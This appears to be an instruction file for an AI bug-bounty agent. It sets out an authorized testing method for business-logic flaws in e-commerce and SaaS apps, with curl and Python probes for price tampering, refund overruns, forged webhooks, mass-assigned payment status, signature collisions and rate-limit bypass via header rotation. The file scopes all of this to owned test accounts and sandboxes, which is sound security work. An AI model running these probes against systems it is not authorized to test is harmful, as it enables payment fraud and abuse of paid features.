---
name: business-logic
category: vulnerabilities
aliases: ["business-logic"]
description: "Executable business logic procedure: price and total integrity, workflow and state shortcuts, idempotency, currency and rounding, quota, refund, entitlement and signature-canonicalization abuse, with the class catalog, exact curl and python3 probes per test, a decision tree, false positives, evidence bar, chain-to-impact and platform execution path."
depends_on: [race-conditions]
---

# Business Logic Flaws

Business logic flaws exploit intended functionality to violate domain invariants: move money
without paying, exceed limits, retain privileges or bypass reviews. Surface: pricing, discounts,
payments, refunds and credits; signup, upgrade, downgrade, trial and suspension; feature gates, role
transitions and approvals; quotas, inventory, entitlements and seats; tenancy; jobs, webhooks and
sagas. Top value: price locks and quote-to-order, discount stacking and once-per-user, auth and
capture and refund sequences, gift cards, proration and seats, partial refunds and return windows,
staff adjustments, usage counters and holds. They need a model of the business, not payloads: the
flaw is a legitimate sequence, an attacker-chosen value, or a client assertion the server trusted.

Deliverable: the actor x action x resource matrix, the invariant register with one falsifier per
invariant, the probe log with a negative control per claim, and the evidence pack showing a
server-side delta. A status code, a UI change, a client-side total or an echo of your write is none
of them.

The deeper method (extract the machine, derive the invariant, cheapest falsifier, server-state
evidence) is owned by **workflow-invariant-testing**; the transition classes (skip-step,
role-extension, terminal-coercion, re-entry, backwards-edge) by **state-machine-traversal**. This
skill keeps the class catalog, discovery signals and per-mechanism probes, and cites those owners
instead of restating their models.

## Ownership and boundaries

|Neighbor skill|Owns|Used here for|
|---|---|---|
|workflow-invariant-testing|machine extraction, invariants, cheapest falsifier, evidence standard|the method behind every test|
|state-machine-traversal|transition classes and machine building|the vocabulary for T6|
|race-conditions|synchronisation, window widening, single-packet|T7's parallel pair|
|business-logic-mapper|surface map and economic invariant list|T1's matrix|
|coupon-abuse|promotion engine, redemption series, code inventory|T2 defers the redemption model|
|payment-ecommerce, card-funding-logic, authority-graph, auth-matrix-systematic, cross-tenant-isolation, idor|payment rails, who may act, tenancy|T2, T4 and T12 hand off to the owner|
|proof-of-impact, triage-validity|severity translation and acceptance|the chain table and evidence bar|

One root cause, one finding: endpoints behind one missing control attach to it; a different control
is a different finding, and one invariant is not reported twice because two surfaces render it.

## Scope gate

1. Scope: `program_intel` with `action="scope"`, `platform` and `handle` confirms the host is in
   scope; `action="detail"` gives the summary. It returns no policy text, so the rules deciding
   what is allowed (sandbox, test accounts, financial steps, rate limits) are read from the program
   page and written into a fact first. No policy text means no financial action.
2. Identity: two researcher-owned test accounts via `obsidra_test_account` (`action="plan"` before
   `action="register"`; at most 2 per call, 8 per target, 60 s cooldown) and one owned object per
   account. Never a customer account or object, even when an id is guessable.
3. Money and volume: real funds move only in a program sandbox, test merchant or test instrument;
   with none, the finding is the missing control plus arithmetic on owned objects. Six requests per
   hypothesis, two owned objects per invariant, at most four concurrent requests, no bulk
   enumeration, and stop at the first proof.
4. State and data: record every mutation and restore it (cancel owned orders, delete owned
   accounts, reconcile sandbox charges), say what could not be restored, and mask identifiers so no
   customer data, token or full number reaches the report body.

## Discovery signals

|Signal|Where to find it|Why it is vulnerable|
|---|---|---|
|Cart or checkout flow with steps|Feature, traffic|Step-skip and parameter mutation|
|Coupon or promo input|Feature|Stacking, reuse, cross-user redemption|
|Subscription or plan upgrade|Feature|Plan confusion, trial extension, retention|
|Currency selector|Feature|Rounding arbitrage, stale rate|
|Referral or invite system|Feature|Self-referral, loop, bonus stacking|
|Quote or manual pricing|Feature|Price lock race, quote-to-order swap|
|Gift card or voucher|Feature|Negative transfer, self-redemption|
|Free trial signup|Feature|Trial reset via identity variant|
|Waitlist, queue or seat licensing|Feature|Position manipulation; seat-assignment race, phantom seats|
|Usage-based billing|Feature|Late or under-reporting, meter reset|
|Import or export feature|Feature|Import bypasses validation; export crosses tenants|

## Mechanism table

|Mechanism|The assumption that breaks|Signal|Test|
|---|---|---|---|
|Client-computed total|Server recomputes price, tax, total|body `amount` accepted|T2|
|Price intent versus live object|A priced intent is frozen and invalidated on change|session and cart diverge|T2|
|Currency swap|One currency chain quote to capture|currency changes later|T2|
|Discount stacking and scope|Exclusivity and scope enforced at redemption|codes stack, scope ignored|T2|
|Single-use discount|Per-user and per-order limits are durable|second redemption accepted|T2|
|Quantity, price and boundary values|Quantity and total move together; zero and negative rejected|zero/negative quantity or amount accepted|T3|
|Rounding and divisor|Count bounded; parts sum to whole|divisor zeroes instalments|T3|
|Refund cap|Refunds never exceed captured|partials above capture|T4|
|Refund of discounted order|Refund apportions the discount|pre-discount total refunded|T4|
|Gift card loop|Redemption one-way; value conserved|buy at discount, redeem at face|T4|
|Trial reset identity|Trial bound to durable identity|alias, case, plus-address, device|T5|
|Entitlement and capability after downgrade|Re-checked when the action runs; revoked with the role|old session keeps premium or admin|T5|
|Suspension grace|Suspension stops state changes|action succeeds in grace window|T5|
|Step skip|Each transition enforces its predecessors|later step from fresh object|T6|
|Replay, late mutation and out-of-order execution|Intent binds the version; finalise follows verify|mutate after approval; reverse order commits|T6|
|Idempotency key scope|Key scoped to principal and persisted|foreign key replays|T7|
|Duplicate submission|One event gives one durable effect|retry makes two orders|T7|
|Check-then-write counter|Guard and write are atomic|parallel requests all validate|T7|
|Approval separation|Approver differs; approval binds version|self-approval, cap split|T8|
|Mass assignment on state|Server-owned fields are not writable|`status`, `verified`, plan writable|T8|
|Security-check failure mode|A failed check fails closed|missing signature processes|T8|
|Quota boundary and reset clock|Limit keyed to durable identity and server clock|off-by-one at the cutoff|T9|
|Reservation and meter drift|Holds release once; metering idempotent|seats stay allocated; duplicate usage billed once|T9|
|Signature canonicalisation|The signed byte string is injective|concatenation collision|T10|
|Cross-channel parity|Every surface enforces the same guard|mobile or GraphQL skips check|T11|
|Webhook and job trust|Callbacks authenticated; jobs keep authorization|forged callback moves state|T12|
|Tenant selector|Every write scoped by the token's tenant|body `tenant_id` used|T12|
|Reverse and cancel path|Undo revalidates and rolls back|cancel keeps the grant|T12|
|Patch-adjacent variant|One fix covers every mutation primitive|same invariant via another path|T12|

## Decision tree

```
Multi-step flow that moves money, value, entitlement or privilege:
- Business value in the body? amount/price/total/quantity/currency/divisor -> T2
  and the invoice; one path differs -> T11; count/split/duration divides -> T3.
- State held across requests? paid intent -> mutate elsewhere, finalise (T2);
  guarded transitions -> skip, replay, late mutation (T6); retries -> T7.
- Counter or limit? identity, window, reset clock -> T9; check-then-write -> T7.
- Value granted or clawed back? refund/credit/gift card -> T4; trial/role -> T5.
- Signed, approved or state field? canonicalisation -> T10; approval -> T8.
- Impact: whose value moved, how repeatable, which boundary -> chain table.
```

## Test 1: Matrix, baseline and canonical flow

Rows are actions (view, create, quote, pay, cancel, refund, upgrade, invite, export); columns
principals (anonymous, account A, account B, tenant C, staff); cells the observed status and server
state. Requests come from recorded traffic so probes reuse the exact headers and cookies. Write
invariants: conservation of value, uniqueness (one event one effect), monotonicity (counters never
decrease), exclusivity (one active subscription).

```bash
# Baseline reads for one owned object, captured from traffic_search first.
B="https://app.example.test"; TOK="<test-account-A-token>"; OID="<owned-order-id>"
for path in "orders/$OID" "orders/$OID/invoice" "orders/$OID/refunds" "me/entitlements"; do
  out="/tmp/bl-base-$(echo "$path" | tr '/' '_').json"
  code=$(curl -sS -o "$out" -w '%{http_code}' "$B/api/v1/$path" -H "Authorization: Bearer $TOK")
  echo "path=$path status=$code bytes=$(wc -c < "$out")"
done
python3 -m json.tool < /tmp/bl-base-orders_<owned-order-id>.json | head -40
```
Re-read every baseline after each probe: a change that appears only in the writing response proves
nothing. Capture the step flags (stepToken, paymentIntentId, orderStatus, reviewState, approvalId)
and test their reuse across users and sessions.

## Test 2: Price, currency and discount boundary

Four places compute an amount: displayed, charged, finalised, recorded. Check whether any two read
different sources. The promotion engine is owned by **coupon-abuse**; here test the checkout side: a
stale price, a code discounting after disqualification, a shipping tier swapped after the quote, or
a client-set tax field.

```bash
# Quote: canonical, then one variable changed per call. Complete in the sandbox first.
B="https://app.example.test"; TOK="<test-account-A-token>"; CART="<owned-cart-id>"
curl -sS -o /tmp/bl-quote.json -w 'canon=%{http_code}\n' -X POST "$B/api/v1/checkout/quote" \
  -H "Authorization: Bearer $TOK" -H "Content-Type: application/json" -d "{\"cart_id\":\"$CART\"}"
for body in "{\"cart_id\":\"$CART\",\"total\":1}" "{\"cart_id\":\"$CART\",\"currency\":\"IDR\"}" \
            "{\"cart_id\":\"$CART\",\"items\":[{\"sku\":\"<owned-sku>\",\"quantity\":0}]}"; do
  label=$(printf '%s' "$body" | md5sum | cut -c1-8)
  curl -sS -o "/tmp/bl-quote-$label.json" -w "$label=%{http_code}\n" -X POST \
    "$B/api/v1/checkout/quote" -H "Authorization: Bearer $TOK" \
    -H "Content-Type: application/json" -d "$body"
done
python3 -c "
import json,glob
for p in sorted(glob.glob('/tmp/bl-quote*.json')):
    d=json.load(open(p)); print(p, {k:d[k] for k in ('subtotal','discount','tax','total','currency') if k in d})
"
```
A tampered quote is a candidate only: complete payment in the sandbox and compare payment intent,
invoice and finalised order. For intent-versus-live, open a session for one cheap owned item, mutate
the cart from a second surface, finalise, read the order contents. A payment intent captured against
a different, more expensive order is the same divergence.

## Test 3: Numeric boundaries and rounding

Send one value family per request with a valid control, then read the invoice, ledger or schedule.
Include locale, timezone and tax region as business selectors: each can shift the ruleset and the
rounding.

```python
#!/usr/bin/env python3
# Numeric boundary sweep for one business parameter. Owned objects only.
# Usage: python3 bl_numeric.py https://app.example.test <test-token> <owned-cart-id>
import json, sys, urllib.request, urllib.error
URL, TOKEN, CART = sys.argv[1], sys.argv[2], sys.argv[3]
CASES = [("control", 1), ("zero", 0), ("negative", -1), ("tiny", 0.01), ("huge", 10**10),
         ("scientific", 1e-7), ("string", "1"), ("bool", True), ("null", None),
         ("array", [1]), ("object", {"value": 1})]
def post(quantity):
    body = json.dumps({"cart_id": CART, "items": [{"sku": "<owned-sku>",
                                                   "quantity": quantity}]}).encode()
    req = urllib.request.Request(URL + "/api/v1/checkout/quote", data=body, method="POST",
        headers={"Content-Type": "application/json", "Authorization": "Bearer " + TOKEN})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        return e.code, e.read(200).decode("utf-8", "replace")
for label, value in CASES:
    status, resp = post(value)
    print(f"case={label:<10} sent={value!r:<14} status={status} body={str(resp)[:120]}")
```
Divisor collapse: raise a user-supplied count, split, duration or frequency until each part rounds
to zero, then read whether the obligation changed and which way the remainder went. Sum check:
the server's parts against the whole, per item and per order. A rounding difference counts only when
it favours the attacker or duplicates value, and after persisted state changed.

## Test 4: Refund, credit and gift-card arithmetic

Map every path that returns value: refund API, support tool, chargeback, gift-card redeem, credit
grant, referral bonus. The invariant is the ledger: credits minus debits equals balance, and no order
returns more than it captured.

```bash
# Three partial refunds on one captured owned order, then the sum check.
B="https://app.example.test"; TOK="<test-account-A-token>"; OID="<owned-captured-order-id>"; M="<minor-unit>"
for i in 1 2 3; do
  curl -sS -o "/tmp/bl-refund-$i.json" -w "refund-$i=%{http_code}\n" \
    -X POST "$B/api/v1/orders/$OID/refunds" -H "Authorization: Bearer $TOK" \
    -H "Content-Type: application/json" -d "{\"amount\":$M,\"reason\":\"test\"}"
done
curl -sS "$B/api/v1/orders/$OID" -H "Authorization: Bearer $TOK" -o /tmp/bl-order-after.json
python3 -c "
import json
o=json.load(open('/tmp/bl-order-after.json'))
paid=o.get('captured') or o.get('paid_total') or 0
ref=o.get('refunded') or sum(r.get('amount',0) for r in o.get('refunds',[]))
print(f'captured={paid} refunded={ref} delta={ref-paid}'); assert ref<=paid
"
```
The accepted returns are evidence only; the proof is the order or ledger read after the series plus
a second session agreeing. Then reversal and direction: refund a discounted order, cancel after
refund, open a chargeback in the sandbox, refund after consuming a digital good, return accepted
outside the window after the purchase date is modified, a return label used without returning the
item.

## Test 5: Identity, trial and entitlement axes

Entitlement bugs live on transitions: the check is right at the gate and missing when the gated
action runs later. Change the plan, role or identity, keep an old session, call the gated step with
the old state.

```bash
# Entitlement after downgrade: capture the same gated call before and after.
B="https://app.example.test"; TOK="<test-account-A-token>"
curl -sS -o /tmp/bl-before.json -w 'before=%{http_code}\n' "$B/api/v1/premium/export" -H "Authorization: Bearer $TOK"
curl -sS -o /tmp/bl-plan.json -w 'downgrade=%{http_code}\n' -X POST "$B/api/v1/subscription/downgrade" \
  -H "Authorization: Bearer $TOK" -H "Content-Type: application/json" -d '{"plan":"free"}'
curl -sS -o /tmp/bl-after.json -w 'after=%{http_code}\n' "$B/api/v1/premium/export" -H "Authorization: Bearer $TOK"
python3 -c "
import json
for n in ('before','after'):
    try: d=json.load(open(f'/tmp/bl-{n}.json'))
    except ValueError: d={'non_json':True}
    print(n, str(d)[:240])
"
```
Also: demotion (grant admin, remove it, call the admin endpoint with the old session), suspension,
trial reset on one identity axis (email case, plus-address, alias, phone format, tenant recreate,
device, instrument), phantom team members after a seat reduction, and an OAuth app whose
authorization was revoked while its token still works.

## Test 6: Sequence: skip, replay, reorder, late mutation

The machine belongs to **state-machine-traversal**; this is its executable battery. Capture each
step once with `traffic_search` and `traffic_get`, then replay the recorded request with one property
changed. No workflow-probe tool exists in this deployment; do not look for one.

```python
#!/usr/bin/env python3
# Sequence battery over the recorded canonical flow. Auth and cookies stay constant.
# Usage: fill STEPS from traffic_get output, then: python3 bl_sequence.py
import json, urllib.request, urllib.error
BASE, TOKEN = "https://app.example.test", "<test-account-A-token>"
STEPS = [("quote", "POST", "/api/v1/checkout/quote", {"cart_id": "<owned-cart-id>"}),
         ("confirm", "POST", "/api/v1/checkout/confirm", {"quote_id": "<owned-quote-id>"}),
         ("pay", "POST", "/api/v1/checkout/pay", {"order_id": "<owned-order-id>"})]
def call(step, body=None):
    name, method, path, default = step
    data = None if method == "GET" else json.dumps(body if body is not None else default).encode()
    req = urllib.request.Request(BASE + path, data=data, method=method,
        headers={"Content-Type": "application/json", "Authorization": "Bearer " + TOKEN})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read(200).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(200).decode("utf-8", "replace")
print("control", [call(s)[0] for s in STEPS])
print("skip", [call(s)[0] for s in STEPS[1:]])
print("replay", [call(STEPS[0])[0], call(STEPS[0])[0], call(STEPS[1])[0], call(STEPS[2])[0]])
print("late", [call(STEPS[0])[0], "mutate-elsewhere", call(STEPS[2])[0]])
```
Anomaly criterion: a probe whose terminal step returns 2xx where the canonical flow would 4xx is a
candidate; record endpoint, family, canonical and observed status with `record_fact`, then read the
object. Run the reverse order too. Typical machines to name:

| Machine | Violation to try |
|---|---|
| Order draft to paid | Pay before confirm, or write the paid status in the request |
| KYC submitted to approved | Call an approved-user endpoint before the review completes |
| Document draft to published | Set the published status through the update call |
| Withdrawal requested to processed | Call the process endpoint as a non-approver |
| Contest open to closed | Submit with a timestamp past the deadline |

## Test 7: Idempotency, duplicates and check-then-write

One logical event must produce one durable effect. Test key scope, persistence and absence, and the
check-to-write window. Run the sequential control first: a second request the rule rejects proves the
rule.

```python
#!/usr/bin/env python3
# Sequential control plus a bounded parallel pair on one owned object.
# Usage: python3 bl_idem.py https://app.example.test <test-token> <owned-cart-id>
import json, sys, urllib.request, urllib.error
from concurrent.futures import ThreadPoolExecutor
URL, TOKEN, CART = sys.argv[1], sys.argv[2], sys.argv[3]
KEY = "researcher-idem-<random-suffix>"
def submit(key):
    body = json.dumps({"cart_id": CART, "idempotency_key": key}).encode()
    req = urllib.request.Request(URL + "/api/v1/orders", data=body, method="POST",
        headers={"Content-Type": "application/json", "Idempotency-Key": key,
                 "Authorization": "Bearer " + TOKEN})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read(200).decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read(200).decode("utf-8", "replace")
print("same key:", submit(KEY), submit(KEY))
print("two keys:", submit(KEY + "-a"), submit(KEY + "-b"))
with ThreadPoolExecutor(max_workers=2) as pool:
    print("parallel:", list(pool.map(submit, [KEY, KEY])))
```
Count durable effects, not responses: order-list length, ledger rows, grants, refund records. A
duplicate response with one order is fine; two orders from one intent is the finding. Test A's key
replayed by B, key reuse after a delay, a sibling path with the same key, and the pair against a
quota or balance read from another endpoint.

## Test 8: Approval, mass assignment and failure modes

Walk the approval flow legitimately, observe the server-set fields, then try to set them. Two
defects live here: the approver is not checked against the requester, and the state field is bindable
from a normal update. Audit every guard by failure mode.

```bash
# State-field probe: send the object back with the server's own shape.
B="https://app.example.test"; TOK="<test-account-A-token>"; OID="<owned-order-id>"
curl -sS "$B/api/v1/orders/$OID" -H "Authorization: Bearer $TOK" -o /tmp/bl-order.json
python3 -c "
import json
o=json.load(open('/tmp/bl-order.json'))
for f,v in (('status','paid'),('payment_status','paid'),('approved',True),('verified',True)):
    p=dict(o); p[f]=v; json.dump(p,open(f'/tmp/bl-probe-{f}.json','w')); print(f)
" > /tmp/bl-fields.txt
for f in $(cat /tmp/bl-fields.txt); do
  curl -sS -o "/tmp/bl-put-$f.json" -w "$f=%{http_code}\n" -X PUT "$B/api/v1/orders/$OID" \
    -H "Authorization: Bearer $TOK" -H "Content-Type: application/json" --data @"/tmp/bl-probe-$f.json"
done
curl -sS "$B/api/v1/orders/$OID" -H "Authorization: Bearer $TOK" | python3 -m json.tool | head -30
```
Related probes: self-approve; split a cap under the threshold; replay a signed request with a
missing, bad or expired signature; send a request rejected at the end and read whether the field was
written before the verdict; test an allowlist whose default passes and a feature flag whose absence
means enabled. A rejection that changed state is a finding.

## Test 9: Quotas, reservations and metering

Find the documented or implied limit, approach it with owned objects, then test the cutoff, the
reset boundary and the identity axes it is keyed on.

```bash
# Small boundary sweep on one quota. Stop at the first accepted over-limit call.
B="https://app.example.test"; TOK="<test-account-A-token>"
for i in $(seq 1 8); do
  code=$(curl -sS -o "/tmp/bl-quota-$i.json" -w '%{http_code}' -X POST "$B/api/v1/exports" \
    -H "Authorization: Bearer $TOK" -H "Content-Type: application/json" -d '{"range":"owned"}')
  left=$(python3 -c "import json;d=json.load(open('/tmp/bl-quota-$i.json'));print(d.get('remaining',d.get('quota','?')))" 2>/dev/null)
  echo "call=$i status=$code remaining=$left"
done
```
Reset boundary: one call just before and after the stated reset on the server clock; test UTC
versus local, month end, DST and grace windows. Reservations: hold more than you buy, complete one,
read whether the rest release. Metering: send one usage event twice, and check late or duplicate
reports. Then rotate the limit key, one dimension per series:

| Limit key | Bypass to try |
|---|---|
| Per IP | Proxy rotation, X-Forwarded-For, IPv4 versus IPv6 |
| Per session | Clear cookies, incognito, rotate the session token |
| Per account | A second owned account |
| Per endpoint | The same action via v1, v2 or GraphQL |
| Per API key | A second free-tier key |
| Per user agent | Rotate the user-agent string |
| Composite | Rotate the IP but keep the account, or the reverse |
| Per path | Trailing slash, path parameter, query string |
| Time window | Wait for the reset, then burst again |

Method: hit the limit, change one dimension, replay the series; if the counter resets, that
dimension is the key.

## Test 10: Signature canonicalisation

Recover the canonicalisation function (from the bundle with `js_pipeline`, or by differential
signing) and test injectivity: two business payloads must never produce one signed string.

```python
#!/usr/bin/env python3
# Canonicalisation collision probe for one signed request.
# Replace sign() with the recovered scheme, then compare digests for colliding payloads.
import hashlib, hmac
SECRET = bytes.fromhex("<recovered-or-test-secret-hex>")
def sign(email, amount):
    # Delimiter-less form: field name plus value concatenated, no separator.
    return hmac.new(SECRET, f"email{email}amount{amount}".encode(), hashlib.sha256).hexdigest()
PAIRS = [("a@example.test", "100"),
         ("a@example.testamount100", "1"),   # smuggles amount=100 into the email field
         ("a@example.test", "1.0"), ("a@example.test", "1")]
seen = {}
for email, amount in PAIRS:
    d = sign(email, amount)
    print(f"email={email!r:<28} amount={amount:<5} digest={d[:16]}")
    if d in seen:
        print(f"COLLISION with {seen[d]}: two payloads, one signature")
    seen[d] = (email, amount)
```
Verify on the sandbox: send both payloads with the one signature and read which amount the server
adopted. A non-standard scheme is not a finding; a signed request whose value changes without
invalidating the signature is.

## Test 11: Cross-channel parity and bypasses

One transition, one identity, every surface. Diff the guard, not the payload shape.

| Channel A | Channel B | What differs | Probe |
|---|---|---|---|
| Web app | Mobile API | Price validation | Same transition from mobile with a client-computed price |
| REST API | GraphQL API | Middleware, authorization | Same mutation as a GraphQL operation |
| Public API | Partner or internal API | Limits, quotas | Internal host with the public credential |
| Main app | Admin panel | Validation | Admin mutation with fields the main app sanitises |
| Checkout v1 | Checkout v2 | Discount rules | Same cart through both versions |
| Browser | Direct API client | CSRF | The API called directly without the token |

```bash
# One transition, three surfaces, one identity. Diff the guard, not the payload shape.
B="https://app.example.test"; TOK="<test-account-A-token>"; OID="<owned-order-id>"
for surface in rest graphql mobile; do
  case "$surface" in
    rest)    U="$B/api/v1/orders/$OID/cancel";   D='{"reason":"test"}' ;;
    graphql) U="$B/api/graphql";                  D='{"query":"mutation{cancelOrder(id:\"'$OID'\"){status}}"}' ;;
    mobile)  U="$B/mobile/v2/orders/$OID/cancel"; D='{"reason":"test"}' ;;
  esac
  curl -sS -o "/tmp/bl-surf-$surface.json" -w "$surface=%{http_code}\n" -X POST "$U" \
    -H "Authorization: Bearer $TOK" -H "Content-Type: application/json" -d "$D"
done
```
Then the bypass families that change the code path rather than the value: content-type switching
between JSON, form and multipart; method alternation with `X-HTTP-Method-Override` or a state-changing
GET; client recomputation of totals, taxes and discounts; gateway or CDN cached decisions that are not
identity-aware; one service validating a total while another trusts line items; and internal header
trust (`X-Role`, `X-User-Id`) at a service that trusts the edge.

## Test 12: Async, tenancy, reverse paths and variants

Async paths skip the request-time guard and trust their input. Replay a sandbox webhook, reverse the
event order, forge the signature, call the job endpoint without the cron credential, then swap the
tenant selector and walk the reverse path.

```bash
# Replay and forge a sandbox webhook; read the order and ledger after each delivery.
B="https://app.example.test"; TOK="<test-account-A-token>"; OID="<owned-order-id>"
W="$B/api/v1/webhooks/test-payment"
for mode in replay forged; do
  if [ "$mode" = replay ]; then SIG="X-Signature: <valid-test-signature>"; else SIG="X-Signature: 0000"; fi
  curl -sS -o "/tmp/bl-wh-$mode.json" -w "$mode=%{http_code}\n" -X POST "$W" \
    -H "Content-Type: application/json" -H "$SIG" \
    -d "{\"id\":\"$OID\",\"event\":\"payment.settled\",\"status\":\"paid\",\"amount\":1}"
  curl -sS "$B/api/v1/orders/$OID" -H "Authorization: Bearer $TOK" -o "/tmp/bl-wh-state-$mode.json"
done
# Tenant selector: the same write with a foreign tenant id from the body.
curl -sS -o /tmp/bl-tenant.json -w 'foreign=%{http_code}\n' -X POST "$B/api/v1/credits/grant" \
  -H "Authorization: Bearer $TOK" -H "Content-Type: application/json" \
  -d '{"tenant_id":"<tenant-B-id>","amount":1}'
```
Read settlement and ledger after each delivery: no double grant, no regression of a terminal state,
no forged movement. For tenancy, read whether the foreign write was rejected before or after a
partial write; test counters updated without a tenant key, and admin aggregate views crossing
tenants. Reverse path: undo that restores state but not the side effect is partial-rollback
corruption. After a fix, re-enumerate mutation primitives; a token applying to a value changed after
issuance is the variant. Saga and outbox gaps: a compensation that fires without the original
success, and an outbox event delivered twice.

## Validation

1. The invariant has one falsifiable sentence naming the server value that differs: total equals the
   server's parts, one event gives one effect, refund never exceeds capture, entitlement ends with
   the plan.
2. A control passed: the canonical request on a fresh owned object gave the intended result, and the
   boundary rejected the over-limit or out-of-order call first.
3. The crossing is one variable from the control: same principal, headers and cookies, one changed
   field or one extra request.
4. The delta is read after the crossing from a named server endpoint, not the writing response, with
   the arithmetic against the baseline.
5. A second session or endpoint agrees: durable state, not a cache or optimistic update.
6. Impact is bounded in arithmetic you can defend: delta per action times the repeats you ran,
   capped by owned objects and the identity limit.
7. Every object is researcher-owned, every mutation restored or explained, the budget respected.

## False positives

- A promotion, trial or goodwill credit the policy allows is product behaviour.
- A visual inconsistency with no durable state change is not a finding; the record decides.
- A client-side total the server corrects at invoice time is the control working.
- A single discounted order is not abuse; require repetition, stacking or a crossing.
- A rounding difference counts only when it favours the attacker or duplicates value, and only
  after the persisted balance or obligation changed.
- An admin-only operation with proper approval and audit is not a bypass.
- A negative balance in the UI is an artefact until an ordinary follow-up action consumes it.
- A rejected request that left no state is not a finding; one that wrote before the verdict is.
- Being able to send an invite, quote or request is not a privilege; the effect must materialise.
- The same response on two surfaces is not parity; the guard must behave differently.
- A race disproved by the sequential control is not a race; change the mechanism.
- A documented rate or price difference is not arbitrage unless both sides are server-authoritative
  and the attacker chooses the side.

## Chain to impact

|Chain|Steps|Severity shape|
|---|---|---|
|Price tampering|Tampered amount accepted at finalisation|High when repeatable|
|Stale intent|Object mutated elsewhere, paid at the old price|High to critical if unbounded|
|Rounding collapse|Client divisor zeroes instalments|High when the obligation change persists|
|Duplicate fulfilment|Idempotency gap, two orders for one intent|High with the object count|
|Refund overrun|Partials above capture, or API plus support|High; grows with refund surfaces|
|Coupon abuse|Price wrong after the code stops qualifying; procedure in **coupon-abuse**|Medium to high with repetitions|
|Entitlement retention|Old session keeps a paid or admin capability|High when it reaches a paid or admin action|
|Approval bypass|Self-approval or mass-assigned state executes|Critical when it releases funds or privilege|
|Signature collision|Signed value changed with a valid signature|Critical: forged financial instruction|
|Tenant selector|Body tenant moves another tenant's credit|High to critical; the boundary is the impact|
|Webhook forgery|Unsigned or replayed callback settles|High when a state change follows|
|Quota bypass|Rotatable limit key, over-consumption accepted|Medium to high with measured charge|
|Logic plus race|Duplicate benefit before the state update, or two redemptions in the window|High with the repeated-effect count|
|Logic plus IDOR|A workflow leak reveals an id, then a logic path acts on another principal's object|High to critical when the object is a customer's|
|Logic plus CSRF|A victim completes a sensitive step sequence the attacker chose|High when the sequence moves value|

## Evidence bar

- The actor x action x resource matrix with observed status and server state per cell.
- The invariant register: one falsifiable sentence, its witness, falsifier, control.
- Baseline reads: endpoint, status, body hash, server clock.
- The crossing: requests, principal, timestamps, traffic ids, one variable from control.
- The delta: after-read from a different endpoint, arithmetic, durable object count.
- The second-read proof: a fresh session or second endpoint showing the same state.
- The chain: which boundary the delta crosses and how far the evidence supports escalation.
- The restore statement: what changed, what was reverted, requests spent.


Rejected: a status code alone; a client-rendered total; a response echoing your write; a screenshot
with no matching record; one refund with no ledger read; an over-limit call whose rejection you did
not read back; a race with no sequential control. State the demonstrated frequency and the cap you
hit, never invented volume.

## Platform execution path

1. `chain-building` with `vulnclass="business-logic"` before the first probe for the chain
   skeleton and proof bar; `text` with the finding summary, `family="vulnerabilities"` for siblings.
2. `program_intel` with `action="scope"`, `platform` and `handle` confirms each host is in scope;
   `action="detail"` gives the summary. It returns no policy text, so authorization for financial
   steps and test accounts is read from the program page and written into a fact first.
3. `obsidra_test_account` with `action="plan"` and `host` or `signup_url` before registration;
   `action="register"` with `max_accounts=2` and `roles`; `action="list"` for ids; `action="reveal"`
   with `reveal=true` only when a login needs the credential; `action="email_check"` with
   `subject_contains`, `link_regex` or `otp_regex`; `action="delete"` at the end.
4. `traffic_search` with `host`, `contains` for paths (`checkout`, `cart`, `refund`, `coupon`,
   `plan`, `invite`, `webhook`, `admin`) and `body_contains` for fields (`amount`, `currency`,
   `total`, `quantity`, `status`, `tenant`), `limit` at most 10, paging with `page`; `traffic_get`
   with the row `id`; `traffic_blob` with the `hash` when truncated.
5. `browser_session` with `action="open"`, `action="navigate"` with `url`, `action="checkpoint"`
   around a login or state change, `action="screenshot"` for a UI-only flow, `action="har"` to
   import a captured flow; never a substitute for a server read.
6. `js_pipeline` on the bundle for pricing maths, plan checks, flags, coupon constants and the
   signature key or canonicalisation function T10 needs.
7. `recon_run` with `source="wayback"` or `source="commoncrawl"` and the exact `target` for retired
   checkout, quote and admin endpoints; `resume` continues a paged run.
8. `insert_assets` with one `endpoint` asset per action: `url`, `method`, `params` shaped as
   `{location: "body"|"query"|"header", name, value, type}`; `list_assets` first to dedupe.
9. `record_fact` once per verdict: `summary`, `detail` with matrix, invariant and arithmetic,
   `evidence` one line per case, `confidence` observed or inferred, `facts[]` for batches.
10. `report_finding` with `vulnclass="business-logic"`, `severity`, `summary`, `evidence`,
    `description` (root cause, no tool narration), `impact`, `remediation`, `asset_ids`,
    `intent_id`, `traffic_refs` with roles `baseline`, `proof`, `verification`, `supporting`;
    `name` at class plus endpoint within 96 characters.
11. `bind_finding_traffic` with the standalone `finding_id` and verified `traffic_refs`, then
    `get_finding_traffic` before `update_finding_report` with the `evidence_version` read;
    `honeypot_check` before a loop; `add_task_hint` for a chain.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

|Id|What it establishes here|
|---|---|
|`synack-045`|Price fixed when the intent is created, never re-derived at finalisation. T2.|
|`synack-003`|A client-controlled divisor with no server bound collapses rounding to zero. T3.|
|`synack-067`|Balance validation and mutation are separate, so N concurrent requests validate one pre-state. T7.|
|`vendor-022`|Check and update in separate statements yields lost updates: overdraft, double-claimed coupon. T7, T9.|
|`vendor-013`|An authorization predicate reads a stale shadow copy the default state satisfies. T5, T12.|
|`synack-042`|The privilege is granted on invite acceptance; the missing check sits one step before it. T8.|
|`synack-049`|Authorization enforced in the client through request shapes and response flags. T11.|
|`synack-052`|A client-side workflow verdict the server never records. T6, T8.|
|`synack-009`|Mass assignment and forced browsing reach hidden actions. T8 and T11.|
|`synack-036`|The binder accepts fields the form never sends. T8's `status` and plan probes.|
|`given-004`|A rejected value is handled before the verdict, so an error is not proof nothing ran. T8 and T12.|
|`vendor-012`|Signature failures recur because the signed form is not the parsed form. T10.|
|`vendor-030`|An opaque id treated as a capability: a quote or refund code. T12.|

## Pro tips

1. Start from invariants and ledgers, not the UI: prove conservation of value breaks.
2. Recompute totals server-side and flag where the client's number survives.
3. Treat idempotency and retries as first-class: verify scope and persistence.
4. Probe workers and webhooks separately; they often skip auth and rule checks.
5. Validate gates at the service that mutates state, not only at the edge.
